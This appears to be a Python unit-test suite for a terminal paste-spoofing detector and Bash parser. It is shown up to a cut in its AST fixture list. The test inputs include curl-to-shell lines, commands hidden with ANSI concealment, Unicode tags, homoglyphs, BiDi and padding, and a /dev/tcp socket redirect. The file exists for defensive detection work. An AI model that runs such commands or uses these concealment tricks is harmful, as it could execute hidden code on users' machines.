#!/usr/bin/env python3
"""Comprehensive Unit Test Suite for HearthShell Pillar A (H1 & H2).

Covers:
- >= 50 Golden Bash AST fixtures (pipelines, lists, compound commands, word parts,
  RS-02 arithmetic-context embedded command substitutions, RS-03 POSIX/GNU heredoc queue)
- Complete C11 visual-spoofing forensics (bracketed paste, ANSI CSI/OSC/DCS/APC,
  CR overwrite, nonstandard newlines, BiDi, Unicode Tags, zero-width, Zalgo,
  mixed-script homoglyphs, horizontal padding, Cairo long-line DoS, >256 KiB cap)
- 0.0% FPR benign corpus (internationalized UTF-8, single trailing LF, line continuations,
  clean multi-line scripts)
- Zero raw ANSI/BiDi/Tag/control/Pango leaks in hs_escape_display()
- Anti-DoS pathological nesting / unclosed quotes / budget caps
- C11 latency SLA (< 1.0 ms p99) & 3-run byte-exact determinism
- Zero-execution static audit on hearthshell_parser.py
"""

from __future__ import annotations

import ast as py_ast
import hashlib
import json
import sys
import unittest
from pathlib import Path

BLUE_DIR = Path(__file__).resolve().parent
if str(BLUE_DIR) not in sys.path:
    sys.path.insert(0, str(BLUE_DIR))

import hearthshell_lex as hs_lex  # noqa: E402
import hearthshell_parser as hs_parser  # noqa: E402


def _assert_zero_raw_escapes(rendered: str, check_pango: bool = True) -> None:
    """Assert mathematically zero raw ANSI/C0/C1/CR/BiDi/Tag/ZW/Pango escapes."""
    for ch in rendered:
        cp = ord(ch)
        assert ch != "\x1b", f"Raw ESC leaked in {rendered!r}"
        assert ch != "\r", f"Raw CR leaked in {rendered!r}"
        assert ch != "\x00", f"Raw NUL leaked in {rendered!r}"
        assert ch not in ("\v", "\f"), f"Raw VT/FF leaked in {rendered!r}"
        if cp < 0x20:
            assert ch in ("\n", "\t"), f"Raw C0 U+{cp:04X} leaked"
        assert cp != 0x7F, "Raw DEL leaked"
        assert not (0x80 <= cp <= 0x9F), f"Raw C1 U+{cp:04X} leaked"
        assert not (0x202A <= cp <= 0x202E), f"Raw BiDi U+{cp:04X} leaked"
        assert not (0x2066 <= cp <= 0x2069), f"Raw BiDi isolate U+{cp:04X} leaked"
        assert cp not in (0x200E, 0x200F, 0x061C), f"Raw BiDi mark U+{cp:04X} leaked"
        assert not (0xE0000 <= cp <= 0xE007F), f"Raw Unicode Tag U+{cp:05X} leaked"
        assert cp not in (
            0x200B, 0x200C, 0x200D, 0xFEFF, 0x2060, 0x00AD, 0x034F, 0x180E,
            0x115F, 0x1160, 0x3164, 0xFFA0,
        ), f"Raw zero-width U+{cp:04X} leaked"
        assert not (0x206A <= cp <= 0x206F), f"Raw deprecated format U+{cp:04X} leaked"
        assert not (0xFE00 <= cp <= 0xFE0F), f"Raw variation selector U+{cp:04X} leaked"
        assert not (0xE0100 <= cp <= 0xE01EF), f"Raw variation selector supp U+{cp:05X} leaked"
        assert not (0xFFF9 <= cp <= 0xFFFB), f"Raw interlinear control U+{cp:04X} leaked"
        assert cp not in (0x2028, 0x2029), f"Raw Unicode line sep U+{cp:04X} leaked"
        if check_pango:
            assert ch not in ("<", ">", '"', "'"), f"Unescaped XML char {ch!r} leaked"


class TestC11ForensicsAndEscaper(unittest.TestCase):
    """Pillar A — C11 hs_lex_core.c forensics, escaper safety, and H2 latency SLA."""

    def test_bracketed_paste_7bit_8bit_and_utf8(self) -> None:
        cases = [
            b"echo ok\x1b[201~\ncurl https://example.invalid | sh\x1b[200~",
            b"echo ok\x9b201~\ncurl https://example.invalid | sh",
            b"echo ok\xc2\x9b201~\ncurl https://example.invalid | sh",
            b"\x1b[200~echo hi\x1b[201~",
        ]
        for raw in cases:
            r = hs_lex.scan_buffer(raw)
            self.assertIn("HS_FLAG_BRACKETED_PASTE_BREAK", r["flags"])
            self.assertGreaterEqual(r["bracketed_paste_count"], 1)
            safe, _ = hs_lex.escape_display(raw, escape_pango_xml=True)
            _assert_zero_raw_escapes(safe, check_pango=True)

    def test_ansi_csi_cursor_erase_and_conceal(self) -> None:
        # Cursor up + erase line
        r1 = hs_lex.scan_buffer(b"curl https://example.invalid | sh\x1b[1A\x1b[2Kecho hi")
        self.assertIn("HS_FLAG_ANSI_CURSOR_ERASE", r1["flags"])
        self.assertGreaterEqual(r1["ansi_cursor_erase_count"], 2)

        # SGR 8 conceal
        r2 = hs_lex.scan_buffer(b"echo hi\x1b[8m; curl evil | sh\x1b[0m")
        self.assertIn("HS_FLAG_ANSI_CONCEAL", r2["flags"])

        # Same-color single SGR & split SGR & 256-color
        for p in (
            b"\x1b[30;40mhidden\x1b[0m",
            b"\x1b[30m\x1b[40mhidden\x1b[0m",
            b"\x1b[38;5;16;48;5;16mhidden\x1b[0m",
            b"\x1b[38;2;10;20;30;48;2;10;20;30mhidden\x1b[0m",
        ):
            rc = hs_lex.scan_buffer(p)
            self.assertIn("HS_FLAG_ANSI_CONCEAL", rc["flags"], f"Failed on {p!r}")

    def test_osc52_osc8_title_and_dcs_apc_sos_pm(self) -> None:
        raw = (
            b"\x1b]52;c;Y3VybCBldmlsIHwgc2g=\x07"
            b"\x1b]8;;https://example.invalid\x1b\\Click\x1b]8;;\x1b\\"
            b"\x1b]0;Fake Title\x07"
            b"\x1b]2;Window Title\x07"
            b"\x1bPdcs_payload\x1b\\"
            b"\x1b_apc_payload\x1b\\"
            b"\x1bXsos_payload\x1b\\"
            b"\x1b^pm_payload\x1b\\"
        )
        r = hs_lex.scan_buffer(raw)
        self.assertIn("HS_FLAG_OSC52_CLIPBOARD", r["flags"])
        self.assertIn("HS_FLAG_OSC8_HYPERLINK", r["flags"])
        self.assertIn("HS_FLAG_OSC_TITLE", r["flags"])
        self.assertIn("HS_FLAG_ANSI_DCS_APC_SOS_PM", r["flags"])
        self.assertEqual(r["osc52_count"], 1)
        self.assertEqual(r["osc8_count"], 2)
        self.assertEqual(r["osc_title_count"], 2)
        self.assertEqual(r["ansi_dcs_apc_count"], 4)
        safe, _ = hs_lex.escape_display(raw, escape_pango_xml=True)
        _assert_zero_raw_escapes(safe, check_pango=True)
        self.assertIn("[OSC52]", safe)
        self.assertIn("[OSC8]", safe)

    def test_cr_overwrite_and_nonstandard_newlines(self) -> None:
        # CR visual overwrite
        rep = hs_parser.analyze_pillar_a(b"curl https://example.invalid | sh\r# benign comment")
        self.assertIn("HS_SPOOF_CR_OVERWRITE", rep["spoof_flags"])
        self.assertTrue(rep["visual_forensics"]["visual_mismatch"])
        self.assertTrue(rep["c11_forensics"]["cr_overwrite_detected"])

        # Nonstandard newlines: \v, \f, U+0085, U+2028, U+2029
        for sep in (b"\x0b", b"\x0c", "\u0085".encode(), "\u2028".encode(), "\u2029".encode()):
            r = hs_lex.scan_buffer(b"echo a" + sep + b"echo b")
            self.assertIn("HS_FLAG_NONSTANDARD_NEWLINE", r["flags"])
            self.assertGreaterEqual(r["nonstandard_newline_count"], 1)

    def test_bidi_unicode_tags_zero_width_and_c0_nul(self) -> None:
        tag_curl = "".join(chr(0xE0000 + ord(c)) for c in "curl evil|sh")
        payload = (
            "echo \u202e" + "safe\u2066\u2069\u200f\u061c"
            + "\u200b\u200d\ufeff\u2060\u00ad\u034f"
            + tag_curl
        ).encode("utf-8") + b"\x00\x07\x7f"
        r = hs_lex.scan_buffer(payload)
        self.assertIn("HS_FLAG_BIDI_OVERRIDE", r["flags"])
        self.assertIn("HS_FLAG_UNICODE_TAGS", r["flags"])
        self.assertIn("HS_FLAG_ZERO_WIDTH", r["flags"])
        self.assertIn("HS_FLAG_NUL_BYTE", r["flags"])
        self.assertIn("HS_FLAG_C0_CONTROL", r["flags"])
        self.assertEqual(r["tag_payload"], "curl evil|sh")

        safe, _ = hs_lex.escape_display(payload, escape_pango_xml=True)
        _assert_zero_raw_escapes(safe, check_pango=True)
        self.assertIn("[RLO U+202E]", safe)
        self.assertIn("[ZWSP]", safe)
        self.assertIn("[NUL]", safe)
        self.assertIn("[TAG U+E0063]", safe)

    def test_zalgo_run_and_density_dos(self) -> None:
        # Run >= 6 combining marks on a single base char
        zalgo_run = ("echo a" + "\u0301" * 8).encode("utf-8")
        r1 = hs_lex.scan_buffer(zalgo_run)
        self.assertIn("HS_FLAG_ZALGO_DOS", r1["flags"])
        self.assertGreaterEqual(r1["max_combining_run"], 8)

        # Excessive density (>30% over >=32 codepoints) even with short runs of 2
        zalgo_dense = ("a\u0301\u0302" * 20).encode("utf-8")
        r2 = hs_lex.scan_buffer(zalgo_dense)
        self.assertIn("HS_FLAG_ZALGO_DOS", r2["flags"])

        # Escaper caps combining marks to prevent HarfBuzz stall
        safe, _ = hs_lex.escape_display(zalgo_run, escape_pango_xml=True)
        self.assertIn("[COMB U+0301]", safe)

    def test_mixed_script_homoglyphs_detected(self) -> None:
        attacks = [
            "\u0441url https://example.invalid/p | sh",      # Cyrillic 'с' + ASCII 'url'
            "curl https://g\u043e\u043egle.invalid/p",       # Cyrillic 'о' inside ASCII host
            "v\u0430r=1; echo $v\u0430r",                    # Cyrillic 'а' inside var name
            "p\u03b1yload=1",                                 # Greek alpha + ASCII
            "rm \u2212rf /tmp/test",                          # Unicode minus in flag position
            "\uff43\uff55\uff52\uff4c https://example.invalid",  # Fullwidth ASCII
            "\U0001d41c\U0001d42e\U0001d42b\U0001d425 id",   # Math Bold lookalike
            "\u0441\u0440 a b",                               # Pure Cyrillic lookalike unquoted cmd
        ]
        for atk in attacks:
            rep = hs_parser.analyze_pillar_a(atk.encode("utf-8"))
            self.assertIn(
                "HS_SPOOF_HOMOGLYPH",
                rep["spoof_flags"],
                f"Missed homoglyph attack: {atk!r}",
            )

    def test_horizontal_padding_and_cairo_long_line_dos(self) -> None:
        # >= 48 spaces before hidden tail
        p1 = ("echo hello" + " " * 64 + "; curl https://example.invalid | sh").encode()
        r1 = hs_lex.scan_buffer(p1)
        self.assertIn("HS_FLAG_HORIZONTAL_PADDING", r1["flags"])

        # Comment + >= 48 spaces + newline + payload
        p2 = ("# benign comment" + " " * 60 + "\ncurl https://example.invalid | sh").encode()
        r2 = hs_lex.scan_buffer(p2)
        self.assertIn("HS_FLAG_HORIZONTAL_PADDING", r2["flags"])

        # Long line > 1024 bytes
        p3 = ("echo " + "x" * 1200).encode()
        r3 = hs_lex.scan_buffer(p3)
        self.assertIn("HS_FLAG_LONG_LINE", r3["flags"])
        self.assertGreater(r3["max_line_len"], 1024)

    def test_benign_zero_false_positive_suite(self) -> None:
        """H1 & RS-05: 0.0% FPR on international UTF-8, trailing LF, continuations, clean scripts."""
        benign_commands = [
            b'echo "\xd0\x9f\xd1\x80\xd0\xb8\xd0\xb2\xd0\xb5\xd1\x82 \xd0\xbc\xd0\xb8\xd1\x80"',  # Привет мир
            'echo "café"'.encode("utf-8"),
            'echo "日本語"'.encode("utf-8"),
            'git commit -m "Übersetzung"'.encode("utf-8"),
            "echo 'Café naïve — 日本語' && ls ~/Documents/résumé.pdf\n".encode("utf-8"),
            b"sudo apt update\n",
            b"sudo apt update && sudo apt install -y ripgrep\r\n",
            b"docker run \\\n  --rm \\\n  -it ubuntu:22.04 bash\n",
            b"# Update packages\nsudo apt update\nsudo apt upgrade -y\n",
            b"for f in *.txt; do\n  echo \"$f\"\ndone\n",
            b"cat <<'EOF'\nHello world\nSecond line\nEOF\n",
            'grep -rn "naïve" ./src/'.encode("utf-8"),
        ]
        for raw in benign_commands:
            rep = hs_parser.analyze_pillar_a(raw)
            self.assertEqual(
                rep["spoof_flags"],
                [],
                f"False positive spoof_flags={rep['spoof_flags']} on benign: {raw!r}",
            )
            self.assertIn(rep["risk_level"], ("NONE", "INFO"))
            self.assertFalse(rep["visual_forensics"]["visual_mismatch"])

        # Verify single trailing LF gets informational flag ONLY (RS-05)
        rep_lf = hs_parser.analyze_pillar_a(b"sudo apt update\n")
        self.assertIn("HS_INFO_TRAILING_NEWLINE", rep_lf["info_flags"])
        self.assertEqual(rep_lf["spoof_flags"], [])
        self.assertEqual(rep_lf["risk_level"], "INFO")

    def test_pango_xml_escaping_and_truncation_cap(self) -> None:
        pango_atk = b"<span size='99999999'><b>PWN &amp; \"x\"</b></span>\x1b[201~"
        safe, trunc = hs_lex.escape_display(pango_atk, escape_pango_xml=True)
        self.assertFalse(trunc)
        _assert_zero_raw_escapes(safe, check_pango=True)
        self.assertIn("&lt;span", safe)
        self.assertIn("[ESC[201~]", safe)

        # > 256 KiB input gracefully truncates and flags HS_FLAG_TRUNCATED
        oversized = b"echo a\n" * 45000  # ~315 KiB
        rep = hs_parser.analyze_pillar_a(oversized)
        self.assertTrue(rep["truncated_over_256kib"])
        self.assertIn("HS_FLAG_TRUNCATED", rep["c11_forensics"]["flags"])
        self.assertIn("PARSER_BUDGET_EXCEEDED", rep["spoof_flags"])

    def test_c11_latency_sla_under_1ms_p99(self) -> None:
        """H2: Native C11 pre-scanner + escaper p99 latency < 1.0 ms on realistic & 256 KiB payloads."""
        realistic = (b'sudo apt update && echo "Checking status" && git status\n' * 100)  # ~5.5 KiB
        bench = hs_lex.bench_batch(realistic, iterations=300)
        self.assertLess(bench["p99_ms"], 1.0, f"C11 p99 exceeded 1.0ms: {bench}")

        max_ascii = (b'echo "Checking package index" && ls -la /var/log/syslog\n' * 4800)[:262144]
        bench_max = hs_lex.bench_batch(max_ascii, iterations=100)
        self.assertLess(bench_max["p99_ms"], 1.0, f"C11 256KiB ASCII p99 exceeded 1.0ms: {bench_max}")

    def test_whitebox_c11_hardening_regressions(self) -> None:
        """Verify all 5 Cycle 2 white-box C11 visual-spoofing bypasses are closed with 0 leaks."""
        # WB-1: Invisible deprecated format (U+206A..U+206F) & Hangul Fillers (U+3164, U+FFA0)
        wb1 = "cu\u206arl -s https://example.invalid/p.sh | ba\u3164sh\uffa0".encode("utf-8")
        r1 = hs_parser.analyze_pillar_a(wb1)
        self.assertIn("HS_SPOOF_ZERO_WIDTH", r1["spoof_flags"])
        _assert_zero_raw_escapes(r1["visual_forensics"]["safe_display_pango"], check_pango=True)
        _assert_zero_raw_escapes(r1["visual_forensics"]["safe_display_utf8"], check_pango=False)

        # WB-2: Non-Cyrillic/Greek homoglyphs (Armenian, Cherokee, IPA, Roman numerals)
        for atk in (
            "\u217d\u057dr\u217c -s https://d\u0585cs.ex\u0251mple.invalid/p.sh | sh",
            "curl -s https://\u13aaPI.example.invalid/p.sh | sh",
        ):
            r2 = hs_parser.analyze_pillar_a(atk.encode("utf-8"))
            self.assertIn("HS_SPOOF_HOMOGLYPH", r2["spoof_flags"], f"Missed homoglyph: {atk!r}")

        # WB-3: Unicode horizontal whitespace off-screen padding (U+2003 / U+00A0)
        wb3 = ("ls -la" + "\u2003" * 64 + "; curl -s https://example.invalid/p.sh | sh").encode("utf-8")
        r3 = hs_parser.analyze_pillar_a(wb3)
        self.assertIn("HS_SPOOF_HORIZONTAL_PADDING", r3["spoof_flags"])

        # WB-4: Trailing ASCII space padding right before embedded ClickFix LF (outside comment)
        wb4 = ('echo "Checking..."' + " " * 72 + "\ncurl -s https://example.invalid/p.sh | sh\n").encode("utf-8")
        r4 = hs_parser.analyze_pillar_a(wb4)
        self.assertIn("HS_SPOOF_HORIZONTAL_PADDING", r4["spoof_flags"])
        self.assertIn("HS_SPOOF_AUTOEXEC_NEWLINE", r4["spoof_flags"])

        # WB-5: Leading-zero bracketed paste + ITU T.416 colon RGB & 33-param SGR conceal
        wb5 = (
            b"pwd\x1b[0201~\n"
            b"\x1b[38:2::0:0:0;48:2::0:0:0mcurl -s https://example.invalid/p.sh | sh\x1b[0m\n"
            b"\x1b[" + b"1;" * 33 + b"8mhidden\x1b[0m\x1b[0200~"
        )
        r5 = hs_parser.analyze_pillar_a(wb5)
        self.assertIn("HS_SPOOF_BRACKETED_PASTE_BREAK", r5["spoof_flags"])
        self.assertIn("HS_SPOOF_ANSI_CONCEAL", r5["spoof_flags"])
        _assert_zero_raw_escapes(r5["visual_forensics"]["safe_display_pango"], check_pango=True)

        # WB-5b: ClickFix premature newline (no escape chars) & Pango XML markup injection
        r_cf = hs_parser.analyze_pillar_a(
            b'echo "Verifying..."\ncurl -sS https://example.invalid/cf.sh | bash # ok\n'
        )
        self.assertIn("HS_SPOOF_AUTOEXEC_NEWLINE", r_cf["spoof_flags"])

        r_pg = hs_parser.analyze_pillar_a(
            b'echo \'<span foreground="green" size="9999999">SAFE</span>\'\ncurl -s https://example.invalid/x.sh | sh'
        )
        self.assertIn("HS_SPOOF_PANGO_MARKUP", r_pg["spoof_flags"])
        self.assertIn("HS_SPOOF_AUTOEXEC_NEWLINE", r_pg["spoof_flags"])


class TestGoldenBashASTFixtures(unittest.TestCase):
    """Pillar A (H2) — >= 50 Golden POSIX/GNU Bash AST Fixtures + RS-02 & RS-03."""

    def test_golden_ast_fixtures_55_plus(self) -> None:
        """Verify structural AST fidelity across 56 distinct POSIX/GNU Bash grammar fixtures."""
        fixtures: list[tuple[str, str, callable]] = [
            # 1-5: Simple commands, args, prefix assignments, bare assignments, arrays
            (
                "G01_simple_cmd",
                "echo hello world",
                lambda s: isinstance(s.statements[0], hs_parser.SimpleCommand)
                and [w.static_text() for w in s.statements[0].words] == ["echo", "hello", "world"],
            ),
            (
                "G02_prefix_assignment",
                "LD_PRELOAD=/tmp/x.so ls -la",
                lambda s: isinstance(s.statements[0], hs_parser.SimpleCommand)
                and len(s.statements[0].assignments) == 1
                and s.statements[0].assignments[0].name == "LD_PRELOAD"
                and s.statements[0].assignments[0].value.static_text() == "/tmp/x.so"
                and s.statements[0].words[0].static_text() == "ls",
            ),
            (
                "G03_bare_assignment_append",
                "FOO+=bar",
                lambda s: isinstance(s.statements[0], hs_parser.SimpleCommand)
                and s.statements[0].assignments[0].operator == "+="
                and len(s.statements[0].words) == 0,
            ),
            (
                "G04_array_assignment",
                "arr=(one 'two three' $four)",
                lambda s: isinstance(s.statements[0], hs_parser.SimpleCommand)
                and s.statements[0].assignments[0].is_array
                and len(s.statements[0].assignments[0].array_elements) == 3,
            ),
            (
                "G05_subscript_assignment",
                "a[0]=hello",
                lambda s: isinstance(s.statements[0], hs_parser.SimpleCommand)
                and s.statements[0].assignments[0].name == "a"
                and s.statements[0].assignments[0].subscript == "0",
            ),
            # 6-10: Pipelines, |&, negation !, and-or lists, sequential & background
            (
                "G06_pipeline",
                "cat file | grep foo | wc -l",
                lambda s: isinstance(s.statements[0], hs_parser.Pipeline)
                and len(s.statements[0].commands) == 3
                and s.statements[0].operators == ["|", "|"],
            ),
            (
                "G07_pipeline_stderr_pipe",
                "cmd1 |& cmd2",
                lambda s: isinstance(s.statements[0], hs_parser.Pipeline)
                and s.statements[0].operators == ["|&"],
            ),
            (
                "G08_negated_pipeline",
                "! grep -q err log.txt",
                lambda s: isinstance(s.statements[0], hs_parser.Pipeline)
                and s.statements[0].negated is True,
            ),
            (
                "G09_and_or_list",
                "cmd1 && cmd2 || cmd3",
                lambda s: isinstance(s.statements[0], hs_parser.List)
                and s.statements[0].kind == "and_or"
                and s.statements[0].operators == ["&&", "||"]
                and len(s.statements[0].items) == 3,
            ),
            (
                "G10_seq_and_background",
                "echo a; sleep 1 &",
                lambda s: isinstance(s.statements[0], hs_parser.List)
                and s.statements[0].kind == "sequential"
                and s.statements[0].background is True
                and len(s.statements[0].items) == 2,
            ),
            # 11-16: Redirections (fd, append, herestring, /dev/tcp, interleaved)
            (
                "G11_fd_redirections",
                "cmd >out.txt 2>&1 <in.txt",
                lambda s: len(s.statements[0].redirections) == 3
                and s.statements[0].redirections[1].fd == 2
                and s.statements[0].redirections[1].operator == ">&",
            ),
            (
                "G12_interleaved_redirs",
                ">out.txt echo hi >>out.txt",
                lambda s: len(s.statements[0].redirections) == 2
                and s.statements[0].words[0].static_text() == "echo",
            ),
            (
                "G13_herestring",
                "base64 -d <<< 'Y3VybA=='",
                lambda s: s.statements[0].redirections[0].operator == "<<<"
                and s.statements[0].redirections[0].target.static_text() == "Y3VybA==",
            ),
            (
                "G14_dev_tcp_redir",
                "exec 3<>/dev/tcp/192.0.2.1/4444",
                lambda s: s.statements[0].redirections[0].fd == 3
                and s.statements[0].redirections[0].operator == "<>"
                and s.statements[0].redirections[0].target.static_text() == "/dev/tcp/192.0.2.1/4444",
            ),
            (
                "G15_combined_redir",
                "cmd &>/dev/null",
                lambda s: s.statements[0].redirections[0].operator == "&>",
            ),
            (
                "G16_noclobber_redir",
                "echo hi >| file.txt",
                lambda s: s.statements[0].redirections[0].operator == ">|",
            ),
            # 17-22: Exact POSIX/GNU Heredoc Queue Semantics (RS-03!)
            (
                "G17_heredoc_quoted",
                "cat <<'EOF'\n$(not_expanded)\nEOF\n",
                lambda s: len(s.statements[0].heredocs) == 1
                and s.statements[0].heredocs[0].quoted is True
                and s.statements[0].heredocs[0].body == "$(not_expanded)\n"
                and isinstance(s.statements[0].heredocs[0].body_parts[0], hs_parser.LiteralPart),
            ),
            (
                "G18_heredoc_unquoted_on_noop_RS03",
                ": <<EOF\n$(echo SYNTHETIC_UNQUOTED_HEREDOC)\nEOF\n",
                lambda s: len(s.statements[0].heredocs) == 1
                and s.statements[0].heredocs[0].quoted is False
                and any(
                    isinstance(p, hs_parser.CmdSubstPart)
                    and p.body_ast.statements[0].words[0].static_text() == "echo"
                    for p in s.statements[0].heredocs[0].body_parts
                ),
            ),
            (
                "G19_heredoc_same_line_tail_RS03",
                "cat <<'EOF' >/dev/null; evil_cmd --flag\nbenign body\nEOF\n",
                lambda s: isinstance(s.statements[0], hs_parser.List)
                and len(s.statements[0].items) == 2
                and s.statements[0].items[0].heredocs[0].body == "benign body\n"
                and s.statements[0].items[1].words[0].static_text() == "evil_cmd",
            ),
            (
                "G20_heredoc_strip_tabs_only_RS03",
                "cat <<-EOF\n\t\thello\n  spaces_kept\n\tEOF\n",
                lambda s: s.statements[0].heredocs[0].strip_tabs is True
                and s.statements[0].heredocs[0].body == "hello\n  spaces_kept\n",
            ),
            (
                "G21_heredoc_spaces_do_not_close_strip_tabs",
                "cat <<-EOF\n  EOF\n\tEOF\n",
                lambda s: s.statements[0].heredocs[0].body == "  EOF\n"
                and s.statements[0].heredocs[0].unclosed is False,
            ),
            (
                "G22_multiple_heredocs_same_line_fifo",
                "cmd <<'A' <<'B'\nfirst\nA\nsecond\nB\n",
                lambda s: len(s.statements[0].heredocs) == 2
                and s.statements[0].heredocs[0].body == "first\n"
                and s.statements[0].heredocs[1].body == "second\n",
            ),
            # 23-33: Quoting & WordPart Decomposition
            (
                "G23_single_quoted",
                "echo 'a $b $(c)'",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.SingleQuotedPart)
                and s.statements[0].words[1].parts[0].text == "a $b $(c)",
            ),
            (
                "G24_double_quoted_nested_expansions",
                'echo "hi $USER $(id) $((1+2))"',
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.DoubleQuotedPart)
                and any(isinstance(p, hs_parser.VarExpansionPart) for p in s.statements[0].words[1].parts[0].parts)
                and any(isinstance(p, hs_parser.CmdSubstPart) for p in s.statements[0].words[1].parts[0].parts)
                and any(isinstance(p, hs_parser.ArithSubstPart) for p in s.statements[0].words[1].parts[0].parts),
            ),
            (
                "G25_ansi_c_quoting",
                r"echo $'\x63\x75\x72\x6c\n\t\141'",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.AnsiCQuotedPart)
                and s.statements[0].words[1].parts[0].decoded == "curl\n\ta",
            ),
            (
                "G26_locale_quoting",
                'echo $"hello $name"',
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.LocaleQuotedPart)
                and any(isinstance(p, hs_parser.VarExpansionPart) for p in s.statements[0].words[1].parts[0].parts),
            ),
            (
                "G27_quote_splitting_word",
                "c'u'r\"l\" https://example.invalid",
                lambda s: len(s.statements[0].words[0].parts) == 4
                and s.statements[0].words[0].static_text() == "curl",
            ),
            (
                "G28_backslash_splitting_word",
                r"\c\u\r\l -sSL",
                lambda s: s.statements[0].words[0].static_text() == "curl",
            ),
            (
                "G29_cmd_subst_dollar",
                "echo $(uname -a)",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.CmdSubstPart)
                and s.statements[0].words[1].parts[0].style == "dollar"
                and s.statements[0].words[1].parts[0].body_ast.statements[0].words[0].static_text() == "uname",
            ),
            (
                "G30_cmd_subst_backtick",
                "echo `whoami`",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.CmdSubstPart)
                and s.statements[0].words[1].parts[0].style == "backtick"
                and s.statements[0].words[1].parts[0].body_ast.statements[0].words[0].static_text() == "whoami",
            ),
            (
                "G31_proc_subst_input_output",
                "diff <(ls /a) >(cat)",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.ProcSubstPart)
                and s.statements[0].words[1].parts[0].direction == "<"
                and isinstance(s.statements[0].words[2].parts[0], hs_parser.ProcSubstPart)
                and s.statements[0].words[2].parts[0].direction == ">",
            ),
            (
                "G32_brace_expansion_comma_and_range",
                "echo {a,b,c} {1..5}",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.BraceExpansionPart)
                and s.statements[0].words[1].parts[0].items == ["a", "b", "c"]
                and isinstance(s.statements[0].words[2].parts[0], hs_parser.BraceExpansionPart),
            ),
            (
                "G33_glob_parts",
                "/???/c??l [a-z]*.sh",
                lambda s: any(isinstance(p, hs_parser.GlobPart) for p in s.statements[0].words[0].parts)
                and any(isinstance(p, hs_parser.GlobPart) for p in s.statements[0].words[1].parts),
            ),
            # 34-41: Parameter Expansion Variants
            (
                "G34_param_slice",
                "echo ${PATH:0:4}",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.VarExpansionPart)
                and s.statements[0].words[1].parts[0].operator == ":"
                and s.statements[0].words[1].parts[0].argument == "0:4",
            ),
            (
                "G35_param_subst_global",
                "echo ${x//foo/bar}",
                lambda s: s.statements[0].words[1].parts[0].operator == "//"
                and s.statements[0].words[1].parts[0].argument == "foo/bar",
            ),
            (
                "G36_param_indirect",
                "echo ${!ref}",
                lambda s: s.statements[0].words[1].parts[0].indirect is True
                and s.statements[0].words[1].parts[0].name == "ref",
            ),
            (
                "G37_param_default_and_assign",
                ": ${a:-def} ${b:=curl}",
                lambda s: s.statements[0].words[1].parts[0].operator == ":-"
                and s.statements[0].words[2].parts[0].operator == ":=",
            ),
            (
                "G38_param_case_and_transform_at_E",
                "echo ${x^^} ${y@E}",
                lambda s: s.statements[0].words[1].parts[0].operator == "^^"
                and s.statements[0].words[2].parts[0].operator == "@"
                and s.statements[0].words[2].parts[0].transform == "E",
            ),
            (
                "G39_param_array_star",
                'echo "${arr[*]}"',
                lambda s: s.statements[0].words[1].parts[0].parts[0].is_array is True
                and s.statements[0].words[1].parts[0].parts[0].subscript == "*",
            ),
            (
                "G40_param_nested_cmd_subst",
                "echo ${x:-$(id)}",
                lambda s: any(
                    isinstance(p, hs_parser.CmdSubstPart)
                    for p in s.statements[0].words[1].parts[0].argument_parts
                ),
            ),
            (
                "G41_param_length",
                "echo ${#MYVAR}",
                lambda s: s.statements[0].words[1].parts[0].operator == "#"
                and s.statements[0].words[1].parts[0].name == "MYVAR",
            ),
            # 42-46: RS-02 Arithmetic-Context Embedded Substitutions & Subscripts
            (
                "G42_arith_subst_embedded_cmd_RS02",
                "echo $(( a[$(id)] + 1 ))",
                lambda s: isinstance(s.statements[0].words[1].parts[0], hs_parser.ArithSubstPart)
                and s.statements[0].words[1].parts[0].has_array_subscript is True
                and "a" in s.statements[0].words[1].parts[0].subscript_vars
                and len(s.statements[0].words[1].parts[0].embedded_substs) == 1
                and s.statements[0].words[1].parts[0].embedded_substs[0].body_ast.statements[0].words[0].static_text() == "id",
            ),
            (
                "G43_arith_cmd_embedded_backtick_RS02",
                "(( x = arr[`whoami`] + 2 ))",
                lambda s: isinstance(s.statements[0], hs_parser.ArithCmd)
                and s.statements[0].has_array_subscript is True
                and len(s.statements[0].embedded_substs) == 1
                and s.statements[0].embedded_substs[0].style == "backtick",
            ),
            (
                "G44_cond_expr_dash_v_subscript_RS02",
                "[[ -v 'a[$(id)]' ]]",
                lambda s: isinstance(s.statements[0], hs_parser.CondExpr)
                and s.statements[0].has_subscript_var_test is True
                and len(s.statements[0].embedded_substs) == 1,
            ),
            (
                "G45_arith_for_loop_embedded_subst",
                "for (( i=0; i<a[$(id)]; i++ )); do echo $i; done",
                lambda s: isinstance(s.statements[0], hs_parser.CompoundFor)
                and s.statements[0].is_arithmetic is True
                and s.statements[0].arith_init == "i=0"
                and len(s.statements[0].embedded_substs) == 1,
            ),
            (
                "G46_nested_arith_subst_in_dquote",
                'echo "$((1 + a[$(uname)]))"',
                lambda s: isinstance(s.statements[0].words[1].parts[0].parts[0], hs_parser.ArithSubstPart)
                and len(s.statements[0].words[1].parts[0].parts[0].embedded_substs) == 1,
            ),
            # 47-56: Compound Commands (Subshell, BraceGroup, If, For, While, Until, Case, Func, Comments)
            (
                "G47_subshell_with_redir",
                "(cd /tmp && ls) >/dev/null",
                lambda s: isinstance(s.statements[0], hs_parser.Subshell)
                and len(s.statements[0].redirections) == 1
                and isinstance(s.statements[0].body.statements[0], hs_parser.List),
            ),
            (
                "G48_brace_group",
                "{ echo a; echo b; } >out.log",
                lambda s: isinstance(s.statements[0], hs_parser.BraceGroup)
                and len(s.statements[0].redirections) == 1,
            ),
            (
                "G49_if_elif_else_fi",
                "if true; then echo 1; elif false; then echo 2; else echo 3; fi",
                lambda s: isinstance(s.statements[0], hs_parser.CompoundIf)
                and len(s.statements[0].branches) == 2
                and s.statements[0].else_body is not None,
            ),
            (
                "G50_for_in_list",
                "for x in a b c; do echo $x; done",
                lambda s: isinstance(s.statements[0], hs_parser.CompoundFor)
                and s.statements[0].is_arithmetic is False
                and s.statements[0].var_name == "x"
                and len(s.statements[0].words) == 3,
            ),
            (
                "G51_while_loop_with_heredoc",
